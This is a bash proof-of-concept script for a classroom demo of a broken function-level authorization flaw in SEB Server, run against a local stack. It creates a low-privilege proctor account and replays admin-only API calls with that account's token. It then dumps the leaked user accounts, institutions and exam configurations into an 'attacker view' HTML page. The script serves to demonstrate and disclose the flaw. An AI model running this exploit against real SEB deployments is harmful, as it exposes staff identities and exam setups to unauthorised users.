#!/usr/bin/env bash
# ===========================================================================
# SEB Server — BFLA (Broken Function-Level Authorization) LIVE DEMO
# Act 1 : the UI says 403  (you do this in the browser)
# Act 2 : the SAME low-privilege token reads admin data straight from the API
# Target: local demo stack only (http://localhost). Authorised coursework PoC.
# ===========================================================================
set -u
BASE="${BASE:-http://localhost}"
CLIENT="${CLIENT:-guiClient}"; SECRET="${SECRET:-somePW}"
ADMIN="${ADMIN:-super-admin}"; ADMINPW="${ADMINPW:-admin}"
SUPPW="Supervisor@123"
STAMP=$(date +%s)
SUP="proctor_demo_$STAMP"
OUT="$(cd "$(dirname "$0")" && pwd)/attacker_view.html"

cyan(){ printf "\033[36m%s\033[0m\n" "$1"; }
red(){ printf "\033[31m%s\033[0m\n" "$1"; }
grn(){ printf "\033[32m%s\033[0m\n" "$1"; }
hr(){ printf '%.0s=' $(seq 1 72); echo; }
pause(){ echo; read -r -p "   press [enter] to continue..." _; echo; }
tok(){ curl -s -u "$CLIENT:$SECRET" -d grant_type=password \
  -d "username=$1" --data-urlencode "password=$2" "$BASE/api/oauth/token" \
  | python3 -c "import sys,json;print(json.load(sys.stdin).get('access_token',''))"; }

clear
hr; cyan "  SEB SERVER  —  BROKEN FUNCTION-LEVEL AUTHORIZATION (VULN-01) LIVE DEMO"; hr
echo "  Target: $BASE  (local demo stack)"

# --- setup: admin creates the lowest-privilege account (a junior proctor) ----
ADMTOK=$(tok "$ADMIN" "$ADMINPW")
[ -z "$ADMTOK" ] && { red "  Could not reach SEB Server. Start it first (docker compose up -d) and check: curl $BASE/login"; exit 1; }
curl -s -o /dev/null -H "Authorization: Bearer $ADMTOK" \
  --data-urlencode institutionId=1 --data-urlencode "name=Demo Proctor" \
  --data-urlencode surname=TA --data-urlencode "username=$SUP" \
  --data-urlencode language=en --data-urlencode timezone=UTC \
  --data-urlencode userRoles=EXAM_SUPPORTER \
  --data-urlencode "newPassword=$SUPPW" --data-urlencode "confirmNewPassword=$SUPPW" \
  "$BASE/api/admin-api/v1/useraccount"
echo "  [setup] A junior Exam Supervisor was provisioned: $SUP"
echo "          Role: EXAM_SUPPORTER  — the LOWEST privilege (a TA / invigilator)."
pause

# --------------------------------- ACT 1 -----------------------------------
hr; cyan "  ACT 1  —  The UI looks locked down"; hr
echo "  In the browser, log in as the proctor and open an admin page:"
echo
grn  "     URL:      $BASE"
grn  "     Username: $SUP"
grn  "     Password: $SUPPW"
echo
echo "  Then click 'User Account' (or 'Institution') in the menu."
red  "     The UI shows:  403 — You are not allowed to view this page."
echo "  To the audience, the proctor clearly has NO access to admin data."
pause

# --------------------------------- ACT 2 -----------------------------------
hr; cyan "  ACT 2  —  The same proctor's token talks to the API directly"; hr
echo "  The proctor opens DevTools > Application > Local Storage and copies"
echo "  'auth___sebAccessToken'. We reproduce that token here programmatically:"
SUPTOK=$(tok "$SUP" "$SUPPW")
[ -z "$SUPTOK" ] && { red "  supervisor login failed"; exit 1; }
echo "     token: ${SUPTOK:0:28}...(truncated)"
pause

probe(){ # METHOD  PATH  SAVEFILE  EXPECT_NOTE
  local m="$1" p="$2" f="$3" note="$4"
  local code
  if [ "$m" = "POST" ]; then
    code=$(curl -s -o "$f" -w "%{http_code}" -X POST -H "Authorization: Bearer $SUPTOK" \
           -H "Content-Type: application/x-www-form-urlencoded" --data-urlencode "name=Bypass $STAMP" "$BASE$p")
  else
    code=$(curl -s -o "$f" -w "%{http_code}" -X "$m" -H "Authorization: Bearer $SUPTOK" "$BASE$p")
  fi
  if [ "$code" = "200" ]; then
    printf "   %-5s %-38s -> " "$m" "$p"; red "HTTP $code   LEAKED  ($note)"
  else
    printf "   %-5s %-38s -> " "$m" "$p"; grn "HTTP $code   blocked ($note)"
  fi
}

echo "  Replaying admin-only requests with the PROCTOR's token:"
echo
probe GET  /api/admin-api/v1/useraccount        /tmp/seb_users.json   "every user account — should be 403"
python3 - <<'PY'
import json
try:
    d=json.load(open('/tmp/seb_users.json')); rows=d.get('content', d if isinstance(d,list) else [])
    print("      ┌─ Exfiltrated roster "+"-"*34)
    for u in rows[:10]:
        r=",".join(u.get('userRoles', u.get('roles', []) or []))
        print("      │ %-20s %-18s inst=%s  roles=%s" % (u.get('username',''), (u.get('name','')+' '+u.get('surname','')).strip(), u.get('institutionId',''), r))
    print("      └─ %s page(s) of accounts total" % d.get('number_of_pages','?'))
except Exception as e:
    print("      (parse error)", e)
PY
echo
probe GET  /api/admin-api/v1/institution        /tmp/seb_insts.json   "all institutions (multi-tenant)"
probe GET  /api/admin-api/v1/configuration-node  /tmp/seb_configs.json "all SEB exam/connection configs"
echo
echo "  For contrast — the parts that ARE protected (inconsistent enforcement):"
probe GET  /api/admin-api/v1/certificate         /tmp/seb_cert.json    "correctly blocked"
probe POST /api/admin-api/v1/institution         /tmp/seb_write.json   "writes correctly blocked"
pause

# ----------------------------- attacker view -------------------------------
python3 - "$OUT" <<'PY'
import json, sys, html, datetime
out = sys.argv[1]
def load(p):
    try: return json.load(open(p))
    except: return {}
users=load('/tmp/seb_users.json'); insts=load('/tmp/seb_insts.json'); cfgs=load('/tmp/seb_configs.json')
def rows(d):
    return d.get('content', d if isinstance(d,list) else [])
def tbl(items, cols):
    h="".join(f"<th>{c}</th>" for c,_ in cols)
    body=""
    for it in rows(items):
        tds=""
        for _,k in cols:
            v=it.get(k,"")
            if isinstance(v,list): v=", ".join(map(str,v))
            tds+=f"<td>{html.escape(str(v))}</td>"
        body+=f"<tr>{tds}</tr>"
    return f"<table><thead><tr>{h}</tr></thead><tbody>{body}</tbody></table>"
u=tbl(users,[("Username","username"),("Name","name"),("Surname","surname"),("Email","email"),("Roles","userRoles"),("Inst","institutionId")])
i=tbl(insts,[("ID","id"),("Institution","name"),("URL suffix","urlSuffix"),("Active","active")])
c=tbl(cfgs,[("ID","id"),("Config node","name"),("Type","type"),("Inst","institutionId")])
ts=datetime.datetime.now().strftime("%Y-%m-%d %H:%M")
open(out,"w").write(f"""<!doctype html><html><head><meta charset=utf-8>
<title>Exfiltrated via BFLA — Exam Supervisor token</title>
<style>
body{{font:15px/1.5 -apple-system,Segoe UI,Roboto,sans-serif;background:#0b0f17;color:#e5e7eb;margin:0;padding:28px}}
h1{{color:#f87171;margin:0 0 4px}} .sub{{color:#9ca3af;margin-bottom:22px}}
h2{{color:#fca5a5;margin:26px 0 8px;font-size:17px}}
table{{border-collapse:collapse;width:100%;background:#111827;border:1px solid #1f2937;margin-bottom:8px}}
th,td{{padding:7px 10px;border-bottom:1px solid #1f2937;text-align:left}}
th{{background:#1f2937;color:#93c5fd;font-weight:600}}
.badge{{display:inline-block;background:#7f1d1d;color:#fecaca;padding:2px 9px;border-radius:9px;font-size:12px}}
code{{color:#fbbf24}}
</style></head><body>
<h1>⚠ Admin data exfiltrated with a low-privilege Exam Supervisor token</h1>
<div class=sub>VULN-01 (Broken Function-Level Authorization) · captured {ts} · the UI shows this
user a <code>403</code>, the API returned <code>200</code>.</div>
<p><span class=badge>GET /api/admin-api/v1/useraccount → 200</span>
   <span class=badge>GET /institution → 200</span>
   <span class=badge>GET /configuration-node → 200</span></p>
<h2>User accounts (every staff identity on the server)</h2>{u}
<h2>Institutions</h2>{i}
<h2>SEB exam / connection configurations</h2>{c}
</body></html>""")
print("   attacker view written -> "+out)
PY
echo
red "  BOTTOM LINE: the Vue UI's 403 is security theatre. Authorization is NOT"
red "  enforced at the Spring Boot API — a TA-level token reads the whole platform."
echo
echo "  Open the visual summary for the projector:"
grn "     open \"$OUT\""
hr
